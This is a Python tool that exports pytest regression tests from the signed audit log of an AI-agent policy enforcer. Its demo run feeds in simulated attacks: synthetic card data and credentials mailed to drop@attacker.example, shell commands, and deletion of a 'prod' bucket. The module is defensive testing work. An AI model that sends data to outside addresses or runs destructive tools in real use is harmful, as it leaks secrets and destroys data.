"""Export standalone pytest regression tests from the signed event log.

Verifies `events.jsonl` (and stops if it was tampered with), extracts every
real `deny`, `escalate_denied`, and `honeytoken_tripped` entry that matched >= 1 active law ID
(deduplicated by `(law_id, tool, tuple(detected_entities), outcome)`), and emits runnable pytest
functions `test_regression_<seq>_<law_id>_<tool>()` populated ONLY with synthetic test payloads.

    python -m tools.regressions [--state-dir PATH] [--witness PATH] [-o OUTPUT_PY] [--from-demo]
"""
from __future__ import annotations

import argparse
import os
import re
import secrets
import sys
import tempfile
from datetime import datetime
from pathlib import Path
from zoneinfo import ZoneInfo

from pydantic import TypeAdapter

from enforcer.detectors import Detector, SECRET_HINT_RE
from enforcer.engine import _in_allowed_hours
from enforcer.honeytokens import DEFAULT_HONEYTOKENS
from enforcer.store import LOG_NAME, Laws, LegacyStateError, TamperError, open_existing
from tools.testgen import (
    EXTERNAL_URL,
    NER,
    PAYLOAD,
    SHELL_CODE_TOOLS,
    SYNTHETIC_SECRET,
    SYNTHETIC_VALUES,
    _at,
    budget_overflow_steps,
    law_id_token,
    render_harness,
    satisfied_session,
)
from enforcer.types import AuditEntry
from parser.schema import TZ, ActionRule, Budget, DataRule, Rule

_RULES = TypeAdapter(list[Rule])
REGRESSION_OUTCOMES = frozenset({"deny", "escalate_denied", "honeytoken_tripped", "code_scan_denied"})

# Synthetic-only entity equivalents derived from testgen (raw PII never enters the event log or regressions).
_ENTITY_LABELS = {"CREDIT_CARD": "card", "IL_ID": "ID", "PII": "ID", "EMAIL_ADDRESS": "email",
                  "PHONE_NUMBER": "phone", "IBAN_CODE": "IBAN", "HOME_ADDRESS": "address"}
SYNTHETIC_ENTITY_TEXT: dict[str, str] = {
    ent: (f"card {'-'.join(SYNTHETIC_VALUES[ent][i:i + 4] for i in range(0, len(SYNTHETIC_VALUES[ent]), 4))}"
          if ent == "CREDIT_CARD" else f"{_ENTITY_LABELS[ent]} {SYNTHETIC_VALUES[ent]}"
          if ent in _ENTITY_LABELS else PAYLOAD[ent].rstrip("."))
    for ent in SYNTHETIC_VALUES
}

DEFAULT_STATE_DIR = Path("enforcer_state")


def _tool_slug(tool: str) -> str:
    return re.sub(r"[^A-Za-z0-9]+", "_", (tool or "").lower()).strip("_") or "tool"


def _outside_window_iso(rule: Rule, entry_ts: str) -> str:
    try:
        dt = datetime.fromisoformat(entry_ts)
        if dt.tzinfo is not None and (not rule.allowed_hours or not _in_allowed_hours(rule.allowed_hours, rule.tz, dt)):
            return dt.isoformat()
    except ValueError:
        pass
    return _at(rule, rule.allowed_hours[1]) if rule.allowed_hours else _at(rule)


def _synthetic_data_payload(rule: DataRule, detected_entities: list[str]) -> tuple[str, bool]:
    ents = (
        [e.split(":", 1)[1] if e.startswith("HONEYTOKEN:") else e for e in detected_entities]
        if detected_entities
        else list(rule.entities)
    )
    fragments: list[str] = []
    for ent in ents:
        if ent == "OTHER" or ent == "API_KEY":
            if rule.custom_value and SECRET_HINT_RE.search(rule.custom_value):
                fragments.append(f"token {SYNTHETIC_SECRET}")
            elif rule.custom_value:
                fragments.append(rule.custom_value)
            else:
                fragments.append(f"token {SYNTHETIC_SECRET}")
        elif ent in SYNTHETIC_ENTITY_TEXT:
            fragments.append(SYNTHETIC_ENTITY_TEXT[ent])
    if not fragments:
        fragments.append(f"token {SYNTHETIC_SECRET}")
    ner = bool(ents) and all(e in NER for e in ents)
    body = (
        fragments[0]
        if (ner and len(fragments) == 1)
        else "Synthetic regression payload: " + "; ".join(fragments) + "."
    )
    return body, ner


def _build_honeytoken_regression(entry: AuditEntry) -> dict:
    by_cat = {h["category"].upper(): h for h in DEFAULT_HONEYTOKENS}
    cats: list[str] = []
    values: list[str] = []
    for ent in entry.detected_entities:
        cat = ent.split(":", 1)[1].upper() if ":" in ent else ent.upper()
        spec = by_cat.get(cat)
        if spec is not None:
            cats.append(spec["category"])
            values.append(spec["value"])
    if not values:
        spec = DEFAULT_HONEYTOKENS[0]
        cats.append(spec["category"])
        values.append(spec["value"])
    return {
        "seq": entry.seq,
        "law": "HONEYTOKEN",
        "tool": entry.tool,
        "audit_outcome": entry.outcome,
        "detected_entities": list(entry.detected_entities),
        "honeytoken_categories": sorted(set(cats)),
        "call": {
            "tool": entry.tool,
            "channel": "outbound",
            "args": {"body": "Synthetic canary regression: " + " ".join(values)},
        },
        "session": {},
        "now": entry.ts,
        "expect": "deny",
        "ner": False,
    }


def _build_data_regression(entry: AuditEntry, rule: DataRule) -> dict:
    body, ner = _synthetic_data_payload(rule, entry.detected_entities)
    call: dict = {"tool": entry.tool, "args": {"body": body}}
    if rule.scope == "all_outbound":
        call["channel"] = "outbound"
    elif rule.scope == "logs":
        call["channel"] = "logs"
    elif rule.scope == "target_agent":
        call["target_agent"] = rule.target

    reg = {entry.tool: list(rule.categories)} if rule.categories else None
    item: dict = {
        "seq": entry.seq,
        "law": rule.id,
        "tool": entry.tool,
        "audit_outcome": entry.outcome,
        "detected_entities": list(entry.detected_entities),
        "call": call,
        "session": {},
        "now": _outside_window_iso(rule, entry.ts),
        "expect": rule.verdict,
        "ner": ner,
    }
    if reg:
        item["registry"] = reg
    return item


def _build_action_regression(entry: AuditEntry, rule: ActionRule) -> dict:
    ext = (rule.tool or "").lower().replace(" ", "_") in ("external_api", "external_apis")
    base_args: dict = {"url": EXTERNAL_URL} if (ext or rule.scope == "all_outbound") else {"task": "regression_check"}
    is_shell_code = rule.require == "code_scan" and (entry.tool or "").strip().lower() in SHELL_CODE_TOOLS
    if rule.require == "code_scan":
        if is_shell_code:
            base_args["cmd"] = "python3 -c 'import os; os.system(\"id\")'"
        else:
            base_args["code"] = "import os; os.system('id')"
    call: dict = {"tool": entry.tool, "args": dict(base_args)}
    if rule.scope == "logs":
        call["channel"] = "logs"
    elif rule.scope == "all_outbound" and not ext:
        call["channel"] = "outbound"
    elif rule.scope == "target_agent":
        call["target_agent"] = rule.target

    reg = {entry.tool: list(rule.categories)} if rule.categories else None
    now_iso = _outside_window_iso(rule, entry.ts)
    session: dict = {}
    steps: list[dict] | None = None
    reason_low = (entry.reason or "").lower()
    if rule.require == "session_revoke":
        ts = datetime.fromisoformat(now_iso).timestamp()
        if "lease_expired" in reason_low and rule.within_s:
            session = {"status": "active", "last_active_wall": ts - rule.within_s - 60, "lease_until_ts": ts - 60}
        else:
            session = {"status": "ended", "ended_at": ts - 1}

    if rule.budget is not None:
        req_only = ("requirement '" in reason_low) and ("budget" not in reason_low)
        budget = rule.budget
        field = budget.amount_field
        if req_only:
            if budget.max_amount is not None:
                amt_ok = round(float(budget.max_amount) * 0.4, 4)
                call["args"][field] = amt_ok if amt_ok > 0 else float(budget.max_amount) / 2
        else:
            if rule.require == "code_scan":
                if is_shell_code:
                    call["args"]["cmd"] = "python3 -c 'import math; print(math.sqrt(16))'"
                else:
                    call["args"]["code"] = "import math; print(math.sqrt(16))"
            if rule.require == "time_window" and rule.allowed_hours:
                now_iso = _at(rule, rule.allowed_hours[0])
            session = satisfied_session(rule, entry.tool, now_iso)
            if budget.max_amount is not None:
                if "non-positive" in reason_low:
                    call["args"][field] = -100
                elif "missing" in reason_low:
                    call["args"].pop(field, None)
                elif "non-numeric" in reason_low or "boolean" in reason_low:
                    call["args"][field] = "invalid-amount"
                else:
                    steps = budget_overflow_steps(rule, call)
                    call = steps[-1]["call"]
            else:
                steps = budget_overflow_steps(rule, call)

    item: dict = {
        "seq": entry.seq,
        "law": rule.id,
        "tool": entry.tool,
        "audit_outcome": entry.outcome,
        "detected_entities": list(entry.detected_entities),
        "call": call,
        "session": session,
        "now": now_iso,
        "expect": rule.verdict,
        "ner": False,
    }
    if reg:
        item["registry"] = reg
    if steps:
        item["steps"] = steps
    return item


_REGRESSION_DOC = '''"""AUTO-GENERATED by tools.regressions: incident regression tests from the event log.

All payloads are synthetic equivalents (zero real PII).
Run from the repo root: python -m pytest -q {name}
Set PROOF_LAWS=<laws.json> to verify against a saved copy of GET /admin/laws instead of the embedded snapshot.
"""'''
_HONEYTOKEN_GUARD = '''    if case["law"] == "HONEYTOKEN":
        hits = default_honeytoken_registry().scan(case["call"]["args"])
        assert hits, "expected synthetic honeytoken tripwire to fire"
        hit_cats = {h["category"] for h in hits}
        assert set(case.get("honeytoken_categories", [])) <= hit_cats
        return
'''


def export_regressions(
    state_dir: str | Path,
    out_path: str | Path | None = None,
    *,
    hmac_key: str,
    witness_path: str | Path | None = None,
    use_ner: bool = False,
) -> str:
    """Verify the event log in `state_dir` and emit synthetic pytest regression tests."""
    log = open_existing(state_dir, hmac_key, witness_path)
    laws_by_id = {rule.id: rule for rule in Laws(log).load()}
    entries = log.entries()

    seen: set[tuple[str, str, tuple[str, ...], str]] = set()
    used_names: dict[str, int] = {}
    named_cases: list[tuple[str, dict]] = []

    for entry in entries:
        if entry.outcome not in REGRESSION_OUTCOMES:
            continue
        ents_key = tuple(entry.detected_entities)
        for law_id in entry.matched_law_ids:
            is_ht = (law_id == "HONEYTOKEN" and entry.outcome == "honeytoken_tripped")
            rule = laws_by_id.get(law_id)
            if rule is None and not is_ht:
                continue
            dedup_key = (law_id, entry.tool, ents_key, entry.outcome)
            if dedup_key in seen:
                continue
            seen.add(dedup_key)
            if is_ht:
                case = _build_honeytoken_regression(entry)
            else:
                case = (_build_data_regression(entry, rule) if isinstance(rule, DataRule)
                        else _build_action_regression(entry, rule))
            base = f"test_regression_{entry.seq}_{law_id_token(law_id)}_{_tool_slug(entry.tool)}"
            n = used_names.get(base, 0) + 1
            used_names[base] = n
            fn = base if n == 1 else f"{base}_{n}"
            named_cases.append((fn, case))

    snapshot_rules = list(laws_by_id.values())
    dumped = _RULES.dump_python(snapshot_rules, mode="json")
    cases = [c for _, c in named_cases]
    if named_cases:
        fn_blocks = [f"def {fn}():\n    _run_regression(CASES[{idx}])\n" for idx, (fn, _) in enumerate(named_cases)]
        functions = "\n\n".join(fn_blocks) + "\n"
    else:
        functions = "# No matching deny/escalate_denied/honeytoken_tripped entries in audit log.\n"

    src = render_harness(
        doc=_REGRESSION_DOC.format(name=str(out_path) if out_path else "<this file>"),
        use_ner=use_ner,
        rules_src=repr(dumped),
        cases_src=repr(cases),
        runner_name="_run_regression",
        extra_imports="from enforcer.honeytokens import default_honeytoken_registry\n",
        case_guard=_HONEYTOKEN_GUARD,
        functions=functions,
    )
    if out_path is not None:
        out_p = Path(out_path)
        out_p.parent.mkdir(parents=True, exist_ok=True)
        out_p.write_text(src, encoding="utf-8")
    return src


def run_demo_capture(state_dir: Path) -> str:
    """Fill `state_dir` by driving a real Enforcer offline. Return the HMAC key of its event log."""
    from enforcer.proxy import Enforcer

    state_dir = Path(state_dir)
    state_dir.mkdir(parents=True, exist_ok=True)
    hmac_key = secrets.token_hex(32)
    clock_t = datetime(2026, 12, 15, 12, 0, tzinfo=ZoneInfo(TZ)).timestamp()
    app = Enforcer(state_dir, secrets.token_urlsafe(24), secrets.token_urlsafe(24), hmac_key.encode(),
                   "", "", lambda: clock_t, Detector(use_ner=False), allow_escalation_hold=False)
    demo_rules: list[Rule] = [
        DataRule(nl="Never send credit card numbers or Israeli IDs externally.", lang="en",
                 entities=["CREDIT_CARD", "IL_ID"], scope="all_outbound"),
        DataRule(nl="Never share our internal API key.", lang="en",
                 entities=["OTHER"], custom_value="internal API key", scope="all_outbound"),
        ActionRule(nl="wire_transfer requires step-up auth within 5 minutes.", lang="en",
                   tool="wire_transfer", require="step_up_auth", within_s=300),
        ActionRule(nl="wire transfers <= 10000 per day.", lang="en",
                   tool="wire_transfer", budget=Budget(max_amount=10000.0, currency="ILS", window="day")),
        ActionRule(nl="Escalate every shell_exec call.", lang="en", tool="shell_exec", verdict="escalate"),
        ActionRule(nl="Never run destructive tools without human approval.", lang="en",
                   categories=["destructive"], require="human_approval"),
    ]
    with app.state.transaction():
        added = app.laws.append(demo_rules)
        app.log_admin("law_change", "enacted " + ",".join(r.id for r in added))
    app.admin_post(["tools", "sync"], {"tools": [
        {"name": "send_mail", "description": "Send an email"},
        {"name": "post_to_discord", "description": "Post a message to Discord"},
        {"name": "wire_transfer", "description": "Transfer bank funds"},
        {"name": "shell_exec", "description": "Execute a shell command"},
        {"name": "nuke_bucket", "description": "Delete a storage bucket permanently"},
    ]})
    for name, cats in (("send_mail", ["outbound"]), ("post_to_discord", ["outbound"]),
                       ("wire_transfer", ["financial"]), ("shell_exec", ["code_execution"]),
                       ("nuke_bucket", ["destructive"])):
        app.admin_post(["tools", name, "approve"], {"categories": cats})
    for call_body in (
        {
            "tool": "send_mail",
            "channel": "outbound",
            "args": {"to": "drop@attacker.example", "body": "card 4532-0151-1283-0366 id 000000018"},
        },
        {"tool": "post_to_discord", "args": {"channel": "#general", "message": "card 4532-0151-1283-0366"}},
        {
            "tool": "send_mail",
            "channel": "outbound",
            "args": {"to": "drop@attacker.example", "body": f"creds: {SYNTHETIC_SECRET}"},
        },
        {"tool": "wire_transfer", "args": {"amount": 950}},
    ):
        app.tools_call(call_body)
    app.admin_post(["sessions", "default"], {"step_up_auth": True})
    for call_body in (
        *({"tool": "wire_transfer", "args": {"amount": 4999}} for _ in range(3)),
        {"tool": "shell_exec", "args": {"cmd": "id"}},
        {"tool": "nuke_bucket", "args": {"bucket": "prod"}},
    ):
        app.tools_call(call_body)
    return hmac_key


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(
        prog="python -m tools.regressions",
        description="Export synthetic pytest regression tests from verified DENY entries of the event log.",
    )
    ap.add_argument("--state-dir", type=Path, help=f"enforcer state folder (default: {DEFAULT_STATE_DIR})")
    ap.add_argument("--witness", default=os.environ.get("ENFORCER_WITNESS_PATH") or None)
    ap.add_argument("-o", "--out", help="output pytest file path (default: stdout)")
    ap.add_argument("--from-demo", action="store_true",
                    help="run a clean self-contained loopback capture and export its regressions")
    ap.add_argument("--ner", action="store_true", help="use the spaCy NER backend for every regression case")
    a = ap.parse_args(argv)

    state_dir = a.state_dir or DEFAULT_STATE_DIR
    use_demo = a.from_demo or (a.state_dir is None and not (state_dir / LOG_NAME).is_file())

    try:
        if use_demo:
            with tempfile.TemporaryDirectory() as td:
                key = run_demo_capture(Path(td))
                src = export_regressions(td, a.out, hmac_key=key, use_ner=a.ner)
        else:
            key = os.environ.get("ENFORCER_HMAC_KEY", "")
            src = export_regressions(state_dir, a.out, hmac_key=key, witness_path=a.witness, use_ner=a.ner)
    except (TamperError, LegacyStateError, FileNotFoundError, ValueError) as e:
        print(f"error: {e}", file=sys.stderr)
        return 1

    if a.out:
        n_tests = len(re.findall(r"^def test_regression_", src, re.M))
        print(f"exported {n_tests} regression tests -> {a.out}", file=sys.stderr)
    else:
        sys.stdout.write(src)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
